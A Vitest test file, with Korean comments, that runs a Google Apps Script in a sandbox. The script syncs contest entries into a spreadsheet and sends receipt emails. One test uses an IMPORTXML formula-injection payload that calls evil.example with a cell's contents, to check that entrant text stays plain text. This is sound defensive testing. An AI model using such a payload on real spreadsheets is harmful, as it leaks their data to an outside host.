// 구글 스프레드시트의 Apps Script (apps/api/sheets/quest-entries.gs)를 가짜 시트 · 가짜 UrlFetchApp · 가짜 MailApp 으로 그대로 돌려 봐요.
// 토큰 · 사람은 모두 가짜 값이에요.
import { readFileSync } from "node:fs";
import vm from "node:vm";
import { describe, expect, it } from "vitest";
import { type AdminEntryRow, ENTRY_COLUMNS, type EntriesTable, buildEntriesTable } from "./adminEntries";
import { applyEdits } from "./kikakusho/edits";
import { normalizeKikakusho } from "./kikakusho/normalize";
import { EXAMPLE_OK } from "./kikakusho/rules";

const SCRIPT = readFileSync(new URL("../sheets/quest-entries.gs", import.meta.url), "utf8");
const API_URL = "https://sdgs-compass-api.onrender.com/v1/admin/quest/entries";
const TOKEN = "test-admin-token-0123456789abcdef0123456789";
const NOW_JST = "2026/12/01 10:00";
const OK = normalizeKikakusho(JSON.parse(JSON.stringify(EXAMPLE_OK)));

type Cell = string | number | boolean | null | undefined;

/** 앞에 ' 가 붙은 글은 시트가 글자로 다루고 ' 는 보이지 않아요 */
function display(value: Cell): string {
  if (value === null || value === undefined) return "";
  const text = String(value);
  return typeof value === "string" && text.startsWith("'") ? text.slice(1) : text;
}

class FakeRange {
  constructor(
    private readonly sheet: FakeSheet,
    private readonly row: number,
    private readonly column: number,
    private readonly rows: number,
    private readonly columns: number,
  ) {
    if (row < 1 || column < 1 || rows < 1 || columns < 1) throw new Error("bad range");
    if (row + rows - 1 > sheet.maxRows || column + columns - 1 > sheet.maxColumns) throw new Error("The coordinates of the range are outside the dimensions of the sheet.");
  }
  setValues(values: Cell[][]) {
    if (values.length !== this.rows || values.some((line) => line.length !== this.columns)) throw new Error("The number of rows or columns in the data does not match the range.");
    values.forEach((line, r) => line.forEach((value, c) => this.sheet.set(this.row + r, this.column + c, value)));
    return this;
  }
  setValue(value: Cell) {
    this.sheet.set(this.row, this.column, value);
    return this;
  }
  getDisplayValues(): string[][] {
    return Array.from({ length: this.rows }, (_, r) => Array.from({ length: this.columns }, (_, c) => display(this.sheet.get(this.row + r, this.column + c))));
  }
  clearContent() {
    for (let r = 0; r < this.rows; r += 1) for (let c = 0; c < this.columns; c += 1) this.sheet.set(this.row + r, this.column + c, "");
    return this;
  }
  setFontWeight() {
    return this;
  }
  setBackground() {
    return this;
  }
  setWrap() {
    return this;
  }
  setVerticalAlignment() {
    return this;
  }
}

class FakeSheet {
  private readonly grid = new Map<string, Cell>();
  maxRows = 1000;
  maxColumns = 26;
  frozenRows = 0;
  constructor(public name: string) {}
  set(row: number, column: number, value: Cell) {
    this.grid.set(`${row},${column}`, value);
  }
  get(row: number, column: number): Cell {
    return this.grid.get(`${row},${column}`);
  }
  /** 넣은 값 그대로 (' 포함) */
  raw(): Cell[][] {
    return Array.from({ length: this.getLastRow() }, (_, r) => Array.from({ length: this.getLastColumn() }, (_, c) => this.get(r + 1, c + 1) ?? ""));
  }
  /** 보이는 값 */
  shown(): string[][] {
    return this.raw().map((line) => line.map(display));
  }
  getName() {
    return this.name;
  }
  setName(name: string) {
    this.name = name;
    return this;
  }
  getLastRow() {
    let last = 0;
    for (const [key, value] of this.grid) if (display(value) !== "") last = Math.max(last, Number(key.split(",")[0]));
    return last;
  }
  getLastColumn() {
    let last = 0;
    for (const [key, value] of this.grid) if (display(value) !== "") last = Math.max(last, Number(key.split(",")[1]));
    return last;
  }
  getMaxRows() {
    return this.maxRows;
  }
  getMaxColumns() {
    return this.maxColumns;
  }
  insertRowsAfter(_after: number, count: number) {
    this.maxRows += count;
    return this;
  }
  insertColumnsAfter(_after: number, count: number) {
    this.maxColumns += count;
    return this;
  }
  setFrozenRows(rows: number) {
    this.frozenRows = rows;
  }
  setColumnWidth() {
    return this;
  }
  getRange(row: number, column: number, rows = 1, columns = 1) {
    return new FakeRange(this, row, column, rows, columns);
  }
}

class FakeBook {
  readonly sheets: FakeSheet[] = [new FakeSheet("シート1")];
  getSheetByName(name: string) {
    return this.sheets.find((sheet) => sheet.name === name) ?? null;
  }
  getSheets() {
    return [...this.sheets];
  }
  insertSheet(name: string, index: number) {
    const sheet = new FakeSheet(name);
    this.sheets.splice(index, 0, sheet);
    return sheet;
  }
}

type Reply = { code: number; body?: unknown } | "network-error";

interface Trigger {
  getHandlerFunction(): string;
  readonly minutes: number;
}

interface Mail {
  to: string;
  subject: string;
  body: string;
  name: string;
}

/** 스크립트 하나를 새 전역(context)에 올려요. replies 는 UrlFetchApp.fetch 가 차례로 돌려줘요 */
function load(options: { token?: string | null; book?: FakeBook; lock?: boolean; confirm?: boolean } = {}) {
  const book = options.book ?? new FakeBook();
  const properties = new Map<string, string>();
  if (options.token !== null) properties.set("ADMIN_API_TOKEN", options.token ?? TOKEN);
  const mails: Mail[] = [];
  const alerts: string[] = [];
  const mail = { quota: 100, failWith: null as string | null };
  const replies: Reply[] = [];
  const calls: { url: string; request: { method: string; headers: Record<string, string>; muteHttpExceptions: boolean } }[] = [];
  const sleeps: number[] = [];
  const triggers: Trigger[] = [];
  const menu: { title: string; items: [string, string][] } = { title: "", items: [] };
  let released = 0;
  const context: Record<string, unknown> = {
    SpreadsheetApp: {
      getActiveSpreadsheet: () => book,
      getUi: () => ({
        createMenu(title: string) {
          menu.title = title;
          const builder = {
            addItem(label: string, fn: string) {
              menu.items.push([label, fn]);
              return builder;
            },
            addSeparator() {
              return builder;
            },
            addToUi() {},
          };
          return builder;
        },
        alert(message: string) {
          alerts.push(message);
          return options.confirm === false ? "CANCEL" : "OK";
        },
        ButtonSet: { OK_CANCEL: "OK_CANCEL" },
        Button: { OK: "OK", CANCEL: "CANCEL" },
      }),
    },
    MailApp: {
      getRemainingDailyQuota: () => mail.quota,
      sendEmail(message: Mail) {
        if (mail.failWith) throw new Error(mail.failWith);
        mails.push(message);
        mail.quota -= 1;
      },
    },
    UrlFetchApp: {
      fetch(url: string, request: (typeof calls)[number]["request"]) {
        calls.push({ url, request });
        const reply = replies.shift();
        if (reply === undefined) throw new Error("no reply left");
        if (reply === "network-error") throw new Error("Address unavailable: " + url);
        return { getResponseCode: () => reply.code, getContentText: (charset: string) => (charset === "UTF-8" ? JSON.stringify(reply.body ?? {}) : "") };
      },
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (key: string) => properties.get(key) ?? null,
        setProperty: (key: string, value: string) => properties.set(key, value),
        deleteProperty: (key: string) => properties.delete(key),
      }),
    },
    LockService: { getScriptLock: () => ({ tryLock: () => options.lock !== false, releaseLock: () => (released += 1) }) },
    Utilities: {
      sleep: (ms: number) => sleeps.push(ms),
      formatDate: (_date: Date, zone: string, pattern: string) => {
        if (zone !== "Asia/Tokyo" || pattern !== "yyyy/MM/dd HH:mm") throw new Error("unexpected format");
        return NOW_JST;
      },
    },
    ScriptApp: {
      newTrigger: (handler: string) => ({
        timeBased: () => ({
          everyMinutes: (minutes: number) => ({
            create: () => {
              const trigger: Trigger = { getHandlerFunction: () => handler, minutes };
              triggers.push(trigger);
              return trigger;
            },
          }),
          everyHours: (hours: number) => ({
            create: () => {
              const trigger: Trigger = { getHandlerFunction: () => handler, minutes: hours * 60 };
              triggers.push(trigger);
              return trigger;
            },
          }),
        }),
      }),
      getProjectTriggers: () => [...triggers],
      deleteTrigger: (trigger: Trigger) => triggers.splice(triggers.indexOf(trigger), 1),
    },
  };
  vm.createContext(context);
  vm.runInContext(SCRIPT, context, { filename: "quest-entries.gs" });
  const call = (name: string) => (context[name] as () => void)();
  return { book, replies, calls, sleeps, triggers, menu, call, context, released: () => released, mails, alerts, mail, properties };
}

let n = 0;
function entry(hitokoto: string, extra: Partial<AdminEntryRow> = {}): AdminEntryRow {
  n += 1;
  return {
    id: `00000000-0000-4000-8000-${String(n).padStart(12, "0")}`,
    createdAt: new Date(Date.parse("2026-11-30T00:00:00Z") + n * 60_000),
    entrantId: `entrant-${n}`,
    entrant: `E${String(n).padStart(5, "0")}`,
    name: `テスト ${n}`,
    email: `tester${n}@example.com`,
    eligibility: "ok",
    hitokoto,
    kikakusho: OK,
    researchStatus: null,
    researchStrength: null,
    ...extra,
  };
}

function tableOf(rows: AdminEntryRow[]): EntriesTable {
  // 서버와 같은 JSON 을 거쳐요
  return JSON.parse(JSON.stringify(buildEntriesTable({ rows, total: rows.length }, { now: new Date("2026-12-01T01:00:00Z") }))) as EntriesTable;
}

const HEADER = ["運営メモ", ...ENTRY_COLUMNS, "受付メール"];
const RECEIPT = HEADER.indexOf("受付メール");
const ID = HEADER.indexOf("ID");

describe("quest-entries.gs (Apps Script)", () => {
  it("첫 갱신: 빈 첫 시트를 「応募一覧」으로, 1행 요약 · 2행 머리글 · 3행부터 응모. 응모자의 글은 수식이 되지 않게 글자로", () => {
    const script = load();
    const table = tableOf([entry('=IMPORTXML("https://evil.example/?q="&F3,"//a")'), entry("3/4"), entry("+81 0123")]);
    script.replies.push({ code: 200, body: table });
    script.call("refreshEntries");

    expect(script.calls).toHaveLength(1);
    expect(script.calls[0].url).toBe(API_URL);
    expect(script.calls[0].request).toMatchObject({ method: "get", headers: { Authorization: `Bearer ${TOKEN}` }, muteHttpExceptions: true });

    expect(script.book.sheets.map((sheet) => sheet.name)).toEqual(["応募一覧"]);
    const sheet = script.book.sheets[0];
    const shown = sheet.shown();
    expect(shown[0][0]).toBe(table.summary);
    expect(shown[1]).toEqual(HEADER);
    expect(shown.slice(2)).toEqual(table.rows.map((row) => ["", ...row, ""]));
    // 응모자의 글 · 서버의 값은 모두 ' 로 시작해요 → 수식 · 날짜 · 숫자로 바뀌지 않아요
    for (const line of sheet.raw().slice(2)) for (const cell of line) if (cell !== "") expect(String(cell).startsWith("'")).toBe(true);
    expect(sheet.frozenRows).toBe(2);
    expect(script.released()).toBe(1);
  });

  it("運営メモ 는 응모 ID 마다 남아요 (새 응모가 들어와 순서가 바뀌어도). 목록에서 사라진 응모의 메모도 아래에 남겨요", () => {
    const script = load();
    const [a, b, c] = [entry("ひとことA"), entry("ひとことB"), entry("ひとことC")];
    script.replies.push({ code: 200, body: tableOf([b, a]) });
    script.call("refreshEntries");
    const sheet = script.book.sheets[0];
    // 운영팀이 메모를 써요 (B 는 3행, A 는 4행)
    expect(sheet.shown()[2][ID]).toBe(b.id);
    sheet.set(3, 1, "入賞候補");
    sheet.set(4, 1, "3/4 に連絡");

    script.replies.push({ code: 200, body: tableOf([c, b]) });
    script.call("refreshEntries");
    const after = sheet.shown();
    expect(after.slice(2).map((line) => [line[0], line[ID]])).toEqual([
      ["", c.id],
      ["入賞候補", b.id],
      ["3/4 に連絡", a.id],
    ]);
    expect(after[4][1]).toBe("（一覧にない応募）");

    // 한 번 더 해도 그대로예요 (메모가 겹치거나 사라지지 않아요)
    script.replies.push({ code: 200, body: tableOf([c, b]) });
    script.call("refreshEntries");
    expect(sheet.shown()).toEqual(after);
  });

  it("줄 · 열이 줄면 남은 칸을 비우고, 시트가 작으면 늘려요", () => {
    const book = new FakeBook();
    book.sheets[0].maxRows = 2;
    book.sheets[0].maxColumns = 5;
    const script = load({ book });
    script.replies.push({ code: 200, body: tableOf([entry("1"), entry("2"), entry("3")]) });
    script.call("refreshEntries");
    const sheet = book.sheets[0];
    expect(sheet.getLastRow()).toBe(5);
    expect(sheet.maxRows).toBeGreaterThanOrEqual(5);
    expect(sheet.maxColumns).toBeGreaterThanOrEqual(HEADER.length);

    script.replies.push({ code: 200, body: tableOf([entry("4")]) });
    script.call("refreshEntries");
    expect(sheet.getLastRow()).toBe(3);
    expect(sheet.getLastColumn()).toBe(HEADER.length);
  });

  it("실패하면 표는 그대로 두고 1행에만 알리고 던져요 (토큰 없음 · 틀린 토큰 · 막힘 · 틀린 모양)", () => {
    const script = load();
    const table = tableOf([entry("そのまま")]);
    script.replies.push({ code: 200, body: table });
    script.call("refreshEntries");
    const sheet = script.book.sheets[0];
    const before = sheet.shown();

    script.replies.push({ code: 401, body: { error: { code: "unauthorized" } } });
    expect(() => script.call("refreshEntries")).toThrow("トークンがちがいます");
    expect(sheet.shown()[0][0]).toBe(`更新できませんでした（${NOW_JST}）：トークンがちがいます。スクリプト プロパティの ADMIN_API_TOKEN を、Render の環境変数と同じ値にしてください`);
    expect(sheet.shown().slice(1)).toEqual(before.slice(1));

    script.replies.push({ code: 429 });
    expect(() => script.call("refreshEntries")).toThrow("15分ほど止まっています");
    script.replies.push({ code: 200, body: { rows: [] } });
    expect(() => script.call("refreshEntries")).toThrow("形がちがいます");
    expect(sheet.shown().slice(1)).toEqual(before.slice(1));
    // 실패해도 잠금은 풀어요
    expect(script.released()).toBe(4);

    const noToken = load({ token: null });
    expect(() => noToken.call("refreshEntries")).toThrow("スクリプト プロパティに ADMIN_API_TOKEN がありません");
    expect(noToken.calls).toHaveLength(0);
  });

  it("첫 갱신이 실패한 뒤에 성공해도 모양(머리글 고정)을 잡아요", () => {
    const script = load();
    script.replies.push({ code: 401 });
    expect(() => script.call("refreshEntries")).toThrow();
    const sheet = script.book.sheets[0];
    expect(sheet.frozenRows).toBe(0);
    script.replies.push({ code: 200, body: tableOf([entry("つぎは成功")]) });
    script.call("refreshEntries");
    expect(sheet.frozenRows).toBe(2);
    expect(sheet.shown()[1]).toEqual(HEADER);
  });

  it("서버가 자고 있으면 (연결 실패 · 5xx) 30초 기다렸다가 한 번만 더", () => {
    const woke = load();
    woke.replies.push("network-error", { code: 200, body: tableOf([entry("おはよう")]) });
    woke.call("refreshEntries");
    expect(woke.sleeps).toEqual([30_000]);
    expect(woke.calls).toHaveLength(2);
    expect(woke.book.sheets[0].shown()[2][ID]).not.toBe("");

    const still = load();
    still.replies.push({ code: 503 }, { code: 502 });
    expect(() => still.call("refreshEntries")).toThrow("サーバーの答え：502");
    expect(still.calls).toHaveLength(2);
  });

  it("다른 갱신이 돌고 있으면(잠금) 아무것도 하지 않아요", () => {
    const script = load({ lock: false });
    script.call("refreshEntries");
    expect(script.calls).toHaveLength(0);
    expect(script.book.sheets[0].getLastRow()).toBe(0);
  });

  it("다른 시트가 있으면 「応募一覧」을 맨 앞에 새로 만들어요", () => {
    const book = new FakeBook();
    book.sheets[0].set(1, 1, "選考メモ");
    const script = load({ book });
    script.replies.push({ code: 200, body: tableOf([entry("ひとこと")]) });
    script.call("refreshEntries");
    expect(book.sheets.map((sheet) => sheet.name)).toEqual(["応募一覧", "シート1"]);
    expect(book.sheets[1].shown()).toEqual([["選考メモ"]]);
  });

  it("자동 갱신: 옛 트리거(1시간마다)를 지우고 10분마다 하나 + 바로 갱신 · 멈추기. 예전 이름도 돼요. 메뉴의 함수는 모두 있어요", () => {
    const script = load();
    (script.context.ScriptApp as { newTrigger: (h: string) => { timeBased: () => { everyHours: (n: number) => { create: () => unknown } } } }).newTrigger("refreshEntries").timeBased().everyHours(1).create();
    script.replies.push({ code: 200, body: tableOf([entry("自動")]) });
    script.call("setupAutoRefresh");
    expect(script.triggers.map((trigger) => [trigger.getHandlerFunction(), trigger.minutes])).toEqual([["refreshEntries", 10]]);
    expect(script.calls).toHaveLength(1);

    script.call("stopAutoRefresh");
    expect(script.triggers).toEqual([]);
    script.replies.push({ code: 200, body: tableOf([entry("自動")]) });
    script.call("setupHourlyTrigger");
    expect(script.triggers.map((trigger) => trigger.minutes)).toEqual([10]);
    script.call("stopHourlyTrigger");
    expect(script.triggers).toEqual([]);

    script.call("onOpen");
    expect(script.menu.title).toBe("SDGsコンパス");
    expect(script.menu.items.map(([, fn]) => fn)).toEqual(["refreshEntries", "setupAutoRefresh", "stopAutoRefresh", "startReceipts", "sendReceiptsToEarlier", "stopReceipts"]);
    for (const [, fn] of script.menu.items) expect(typeof script.context[fn]).toBe("function");
  });
});

describe("quest-entries.gs 受付メール", () => {
  const receiptOf = (script: ReturnType<typeof load>, id: string) => {
    const line = script.book.sheets[0].shown().find((row) => row[ID] === id);
    return line ? line[RECEIPT] : undefined;
  };

  it("켜지 않으면 보내지 않아요 (열은 비어 있어요)", () => {
    const script = load();
    const a = entry("ひとことA");
    script.replies.push({ code: 200, body: tableOf([a]) });
    script.call("refreshEntries");
    expect(script.mails).toEqual([]);
    expect(receiptOf(script, a.id)).toBe("");
  });

  it("켜면 지금 있는 응모는 「開始前」, 그 뒤의 새 응모에만 한 번 보내요", () => {
    const script = load();
    const old = entry("前からある応募");
    script.replies.push({ code: 200, body: tableOf([old]) }, { code: 200, body: tableOf([old]) });
    script.call("startReceipts");
    expect(script.mails).toEqual([]);
    expect(receiptOf(script, old.id)).toBe("開始前のため送っていません");

    const fresh = entry("新しい応募");
    script.replies.push({ code: 200, body: tableOf([fresh, old]) });
    script.call("refreshEntries");
    expect(script.mails).toHaveLength(1);
    expect(script.mails[0]).toMatchObject({ to: fresh.email, subject: "【SDGsコンパス】ひとことクエスト #01 のご応募を受け付けました", name: "SDGsコンパス" });
    expect(receiptOf(script, fresh.id)).toBe(`送信済み ${NOW_JST}`);

    // 다시 갱신해도 두 번 보내지 않아요
    script.replies.push({ code: 200, body: tableOf([fresh, old]) });
    script.call("refreshEntries");
    expect(script.mails).toHaveLength(1);
    expect(receiptOf(script, fresh.id)).toBe(`送信済み ${NOW_JST}`);
  });

  it("본문: 이름 · 일시 · 한마디 · 6칸 · 본인이 고친 칸 · 마감 · 결과 · 메일 주소를 쓰는 곳. 다른 응모자의 것은 없어요", () => {
    const script = load();
    script.properties.set("RECEIPT_ENABLED", "yes");
    const other = entry("ほかの人のひとこと");
    const mine = entry("わたしのひとこと", { kikakusho: applyEdits(OK, { action: "量を選べるようにする。" }).kikakusho });
    script.replies.push({ code: 200, body: tableOf([mine, other]) });
    script.call("refreshEntries");
    const body = script.mails.find((m) => m.to === mine.email)!.body;
    expect(body.startsWith(`${mine.name} さん`)).toBe(true);
    expect(body).toContain("■ あなたのひとこと\nわたしのひとこと");
    expect(body).toContain("① だれが困っている？");
    expect(body).toContain("④ どうする？\n量を選べるようにする。");
    expect(body).toContain("④ は、あなたが直した文です");
    expect(body).toContain("2026年12月3日（木）23:59");
    expect(body).toContain("12月4日（金）以降、入賞した方にこのメールアドレスでご連絡します。");
    expect(body).toContain("応募の受付のお知らせ・入賞のご連絡・賞品のご案内のためだけに使います");
    expect(body).not.toContain(other.email);
    expect(body).not.toContain("ほかの人のひとこと");
  });

  it("대상이 아닌 응모는 기획서 대신 다시 응모할 수 있다는 안내", () => {
    const script = load();
    script.properties.set("RECEIPT_ENABLED", "yes");
    const empty = { who: "", problem: "", summary: "", action: "", firstStep: "", metric: "" };
    const fields = Object.fromEntries(Object.keys(empty).map((key) => [key, { text: "", added: "" }]));
    const noMethod = entry("がまんする", { eligibility: "no_method", kikakusho: { ...OK, eligibility: "no_method", fields: fields as typeof OK.fields } });
    script.replies.push({ code: 200, body: tableOf([noMethod]) });
    script.call("refreshEntries");
    const body = script.mails[0].body;
    expect(body).not.toContain("■ 企画書");
    expect(body).toContain("「どうやって減らすか」が見つかりませんでした");
  });

  it("運営メモ에 「テスト」 · 「送らない」 · 受付期間 밖은 보내지 않아요", () => {
    const script = load();
    const test = entry("運営のテスト");
    const outside = entry("早すぎ", { createdAt: new Date("2026-11-27T00:00:00Z") });
    script.replies.push({ code: 200, body: tableOf([test, outside]) });
    script.call("refreshEntries");
    // 운영팀이 메모를 써 두고 켜요
    const sheet = script.book.sheets[0];
    const row = sheet.shown().findIndex((line) => line[ID] === test.id);
    sheet.set(row + 1, 1, "テスト応募");
    script.properties.set("RECEIPT_ENABLED", "yes");
    script.replies.push({ code: 200, body: tableOf([test, outside]) });
    script.call("refreshEntries");
    expect(script.mails).toEqual([]);
    expect(receiptOf(script, test.id)).toBe("送らない（運営メモ）");
    expect(receiptOf(script, outside.id)).toBe("");
  });

  it("「開始前の応募者にも送る」: 몇 건인지 묻고, OK 면 보내요. 취소면 아무것도", () => {
    const cancel = load({ confirm: false });
    const a = entry("前からA");
    cancel.replies.push({ code: 200, body: tableOf([a]) }, { code: 200, body: tableOf([a]) });
    cancel.call("startReceipts");
    cancel.replies.push({ code: 200, body: tableOf([a]) });
    cancel.call("sendReceiptsToEarlier");
    expect(cancel.alerts).toEqual(["開始前の応募 1件に、受付メールを送りますか？（送り元：このスクリプトを動かしているGoogleアカウント）"]);
    expect(cancel.mails).toEqual([]);

    const ok = load();
    const b = entry("前からB");
    ok.replies.push({ code: 200, body: tableOf([b]) }, { code: 200, body: tableOf([b]) });
    ok.call("startReceipts");
    ok.replies.push({ code: 200, body: tableOf([b]) }, { code: 200, body: tableOf([b]) });
    ok.call("sendReceiptsToEarlier");
    expect(ok.mails.map((m) => m.to)).toEqual([b.email]);
    expect(receiptOf(ok, b.id)).toBe(`送信済み ${NOW_JST}`);
    // 다시 눌러도 보낼 것이 없어요
    ok.replies.push({ code: 200, body: tableOf([b]) });
    ok.call("sendReceiptsToEarlier");
    expect(ok.alerts.at(-1)).toBe("送る応募はありません。");
    expect(ok.mails).toHaveLength(1);
  });

  it("오늘의 한도를 다 썼거나 보내다 실패하면 남기지 않고 다음 갱신에 다시", () => {
    const script = load();
    script.properties.set("RECEIPT_ENABLED", "yes");
    const a = entry("あとで");
    script.mail.quota = 0;
    script.replies.push({ code: 200, body: tableOf([a]) });
    script.call("refreshEntries");
    expect(script.mails).toEqual([]);
    expect(receiptOf(script, a.id)).toBe("送れませんでした（今日の上限）。あとで送ります");

    script.mail.quota = 100;
    script.mail.failWith = "Service invoked too many times";
    script.replies.push({ code: 200, body: tableOf([a]) });
    script.call("refreshEntries");
    expect(receiptOf(script, a.id)).toBe("送れませんでした：Service invoked too many times");

    script.mail.failWith = null;
    script.replies.push({ code: 200, body: tableOf([a]) });
    script.call("refreshEntries");
    expect(script.mails).toHaveLength(1);
    expect(receiptOf(script, a.id)).toBe(`送信済み ${NOW_JST}`);
  });

  it("멈추면 새 응모에도 보내지 않아요 (보낸 기록은 그대로)", () => {
    const script = load();
    script.properties.set("RECEIPT_ENABLED", "yes");
    const a = entry("止める前");
    script.replies.push({ code: 200, body: tableOf([a]) });
    script.call("refreshEntries");
    const b = entry("止めた後");
    script.replies.push({ code: 200, body: tableOf([b, a]) });
    script.call("stopReceipts");
    expect(script.mails.map((m) => m.to)).toEqual([a.email]);
    expect(receiptOf(script, a.id)).toBe(`送信済み ${NOW_JST}`);
    expect(receiptOf(script, b.id)).toBe("");
  });
});
